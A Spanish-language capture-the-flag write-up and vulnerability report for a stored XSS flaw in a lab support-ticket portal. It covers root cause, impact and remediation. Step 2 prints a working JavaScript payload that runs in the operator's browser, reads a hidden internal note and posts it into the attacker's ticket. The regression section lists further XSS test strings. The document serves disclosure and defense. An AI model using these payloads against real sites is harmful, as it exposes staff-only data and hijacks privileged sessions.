# Candela Entradas — Soporte

**Flag:** VDP{Hil0_R3v3n74_Lin7ern4}

**Resumen**

El portal almacena el cuerpo de los tickets sin escapar y lo inserta como HTML crudo tanto en la vista del comprador (`/tickets/<id>`) como en la vista del operador (`/operador/tickets/<id>`). Eso permite un XSS almacenado: un comprador puede inyectar HTML/JavaScript en el mensaje de su ticket (`POST /tickets/nuevo` o `POST /tickets/<id>/responder`); cuando el operador abre el ticket en su navegador con su sesión, el script se ejecuta en la vista del operador y puede leer la **nota interna** que solo el operador ve (elemento `.nota-interna`, «NOTA INTERNA DEL OPERADOR — NO COMPARTIR CON EL COMPRADOR»). El script usado leyó esa nota y publicó su contenido como respuesta en el hilo del propio ticket del comprador; en la nota aparece la marca `VDP{Hil0_R3v3n74_Lin7ern4}`.

**Pasos para reproducir**

1. Crear una cuenta nueva en `POST /registro` (usuario de fantasía y contraseña de 10+ caracteres; CSRF del formulario). En la prueba se usó `agente.prueba26` con contraseña de prueba.

2. Crear un ticket en `POST /tickets/nuevo` con asunto «Detalle del caso» y un cuerpo que incluya un `<script>` (el portal lo guarda tal cual; el formulario avisa «Puedes escribir texto con formato; el equipo lee el contenido tal como lo envías»). El payload de la prueba:

   ```html
   <p>Detalle del caso con formato para soporte.</p>
   <script>
   (function(){
     function pickCsrf(html){
       var m = html.match(/<meta[^>]+name=["']?csrf["']?[^>]+content=["']([^"']+)["']/i);
       if (m) return m[1];
       m = html.match(/name=["']?csrf["']?[^>]+value=["']([^"']+)["']/i);
       return m ? m[1] : '';
     }
     var csrf = pickCsrf(document.documentElement.outerHTML);
     var box = document.querySelector('.nota-interna');
     var nota = box ? ((box.querySelector('pre') || box).innerText) : 'SIN_NOTA';
     var texto = 'NOTA INTERNA:\n' + nota;
     function enc(o){ return Object.keys(o).map(function(k){
       return encodeURIComponent(k)+'='+encodeURIComponent(o[k]); }).join('&'); }
     // Publicar la nota en mi propio ticket usando mis propias credenciales
     fetch('/ingresar', {method:'POST', credentials:'same-origin',
       headers:{'Content-Type':'application/x-www-form-urlencoded'},
       body: enc({csrf: csrf, usuario:'agente.prueba26', clave:'Prueba-Candela-2026'})})
       .then(function(){ return fetch('/tickets/11', {credentials:'same-origin'}); })
       .then(function(r){ return r.text(); })
       .then(function(txt){
         var c = pickCsrf(txt);
         return fetch('/tickets/11/responder', {method:'POST', credentials:'same-origin',
           keepalive:true, headers:{'Content-Type':'application/x-www-form-urlencoded'},
           body: enc({csrf: c, cuerpo: texto})});
       }).catch(function(){});
   })();
   </script>
   ```

   La respuesta de creación es `303` a `/tickets/11`. Al ver el ticket como comprador (`GET /tickets/11`), el cuerpo se devuelve crudo dentro de `<div class="mensaje-cuerpo">…<script>…</script>…</div>` (sin escapar), con `<body data-rol="jugador">`.

3. Pedir que el operador abra el ticket: `POST /tickets/11/bot` con el CSRF de la sesión. La página muestra «El operador está abriendo el ticket ahora mismo» y luego «El operador abrió el ticket y continúa la revisión.». El bot real abre el ticket en la vista de soporte: en la prueba la URL activa del DOM fue `http://127.0.0.1:8080/operador/tickets/11`, con `<body data-rol="operador">` y el bloque de nota interna:

   ```
   #11 · Detalle del caso   ABIERTO · CUENTA AGENTE.PRUEBA26
   NOTA INTERNA DEL OPERADOR — NO COMPARTIR CON EL COMPRADOR
   VDP{Hil0_R3v3n74_Lin7ern4}
   Referencia interna de Candela Entradas
   ```

   El DOM del operador contiene `<aside class="nota-interna"><header>…</header><pre>VDP{Hil0_R3v3n74_Lin7ern4}</pre>…</aside>` (la clase está en `/estatico/estilo.css`: `.mensaje`, `.mensaje.operador`, `.nota-interna pre`). La vista del operador solo tiene el formulario de salida (`/salir`); no hay formulario de respuesta en esa vista. El payload se ejecutó en ese navegador y leyó el texto de `.nota-interna pre`.

4. Leer el hilo del propio ticket (`GET /tickets/11`) unos segundos después: aparece un mensaje nuevo —publicado con mi propia cuenta— con el contenido de la nota interna y la marca:

   ```
   NOTA INTERNA: VDP{Hil0_R3v3n74_Lin7ern4}
   ---
   rol=operador url=http://127.0.0.1:8080/operador/tickets/11
   … NOTA INTERNA DEL OPERADOR — NO COMPARTIR CON EL COMPRADOR
   VDP{Hil0_R3v3n74_Lin7ern4} Referencia interna de Candela Entradas …
   ```

5. Controles y límites: la cuenta del operador no se conoce ni se ha usado para iniciar sesión; no se leyeron ni exfiltraron cookies/sesiones de otras cuentas; la escritura en el hilo se hizo con las credenciales de la cuenta de prueba del comprador (`agente.prueba26`) sobre su propio ticket. La vista del operador está en `/operador/tickets/11` y no es accesible con la sesión de comprador; `/boveda` y otras rutas no participan. No se enviaron datos fuera del dominio (todo `fetch` es mismo origen).

**Causa raíz**

El portal trata el cuerpo de los mensajes como HTML de confianza: lo guarda sin sanear y lo renderiza sin escape en las dos vistas del ticket —la del comprador (`/tickets/<id>`) y la del operador (`/operador/tickets/<id>`)—. Es un XSS almacenado/persistente (CWE-79). Cuando el operador abre el ticket con su sesión, el `<script>` del comprador se ejecuta en el origen del portal con los privilegios del operador; como la página del operador incluye en el DOM la nota interna que no se envía al comprador, el script puede leerla (`document.querySelector('.nota-interna pre').innerText`) y publicarla en el hilo del comprador (o realizar otras acciones con la sesión del operador). El problema no es la característica de formato en sí, sino permitir HTML/JS sin sanitizar y confiar en él en una sesión privilegiada.

**Impacto**

Cualquier comprador con una cuenta puede ejecutar código en el navegador del personal de soporte cada vez que este abre su ticket. El script obtiene acceso a la información interna del operador que no debería ver el comprador (notas internas como `VDP{Hil0_R3v3n74_Lin7ern4}`, referencias internas, datos del DOM de la cola de soporte) y puede realizar peticiones con la sesión del operador dentro del portal. Afecta a todos los tickets que el operador abra: un mensaje malicioso persiste en el hilo y se vuelve a ejecutar en cada revisión, y las notas internas de otros compradores/clientes podrían quedar expuestas igualmente mientras el operador navega. En producción esto rompe la confidencialidad de las notas internas y la separación entre la vista del comprador y la del equipo.

**Remediación sugerida**

1. Escapar por defecto todo contenido aportado por el comprador al renderizarlo en HTML (templates con autoescape o `html.escape`), y no insertarlo como HTML crudo ni en la vista del comprador ni en la del operador. Si el formato es una función del producto, procesar el texto en servidor con un sanitizador estricto de lista blanca (p. ej. Bleach/DOMPurify con etiquetas mínimas como `b`, `i`, `em`, `strong`, `p`, `br`; sin `script`, `iframe`, `object`, `svg`, eventos `on*`, `style` ni atributos peligrosos; esquemas de URL limitados a `http(s)`/relativos) y renderizar el resultado sanitizado en **ambas** vistas; para texto plano usar `textContent`/escape, no `innerHTML`.
2. Añadir defensa en profundidad con `Content-Security-Policy` estricta (`default-src 'self'; script-src 'self'` sin `unsafe-inline`, etc.) y separar el personal de soporte en un origen/subdominio distinto o un panel aislado, de modo que un fallo en la aplicación de compradores no comparta origen con la sesión del operador.
3. Mantener escapes y validación también en la salida de asunto, nombres y cualquier otro dato del usuario; no confiar en el DOM del operador para secretos que el script de la página no necesite, y revisar que la nota interna no quede accesible a scripts de contenido del ticket.
4. Pruebas de regresión: (a) crear un ticket nuevo con `<script>alert(1)</script>`, `<img src=x onerror=...>`, `<svg onload=...>` y entidades, y verificar que en la vista del comprador y en `/operador/tickets/<id>` aparecen como texto (no como elementos/ejecución de eventos, sin nodos `script` ni `img` con `onerror`); (b) el DOM del operador no contiene notas internas en un elemento legible por el contenido del ticket; (c) el botón de revisión no ejecuta código inyectado; (d) revisar CSP y que no haya `unsafe-inline`.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 2, «Candela Entradas — Soporte»; portada, `/estatico/estilo.css` (`.nota-interna`, `.mensaje.operador`, `.hoja`), formularios `POST /registro`, `POST /tickets/nuevo`, `POST /tickets/<id>/responder`, `POST /tickets/<id>/bot`; vistas `GET /tickets/<id>` (`data-rol="jugador"`) y `GET /operador/tickets/<id>` (`data-rol="operador"`).
- Evidencia de la prueba: ticket 11 (`Detalle del caso`), `POST /tickets/11/bot`; DOM del operador con `NOTA INTERNA DEL OPERADOR — NO COMPARTIR CON EL COMPRADOR` y `VDP{Hil0_R3v3n74_Lin7ern4}`; mensaje resultante en `GET /tickets/11`.
- OWASP Top 10 2021 A03:2021 – Injection (XSS): https://owasp.org/Top10/A03_2021-Injection/ · CWE-79: https://cwe.mitre.org/data/definitions/79.html
